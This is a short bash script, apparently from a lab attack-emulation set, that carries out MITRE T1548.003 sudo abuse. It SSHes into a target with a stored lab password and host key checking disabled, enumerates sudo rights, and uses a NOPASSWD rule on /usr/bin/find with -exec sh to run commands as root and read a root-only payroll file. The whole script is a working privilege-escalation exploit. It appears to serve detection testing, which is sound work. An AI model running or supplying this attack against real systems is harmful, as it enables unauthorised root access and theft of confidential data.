#!/usr/bin/env bash
# T1548.003 — sudo misconfiguration abuse (labuser NOPASSWD /usr/bin/find).
# Runs ON attack-runner:  bash t1548_003_sudo_abuse.sh <target-ip>
# Story: attacker holds labuser credentials, enumerates sudo rights, abuses an
# over-permissive GTFOBins-classic rule to read a root-only file.
set -euo pipefail
TARGET="${1:?usage: $0 <target-ip>}"
PW="${LABUSER_PW:-lab-pw-1}"
SSH="sshpass -p $PW ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 labuser@$TARGET"

$SSH 'sudo -n -l; sudo -n /usr/bin/find /srv -maxdepth 1 -exec sh -c "id; head -1 /srv/finance/payroll.csv" \;'
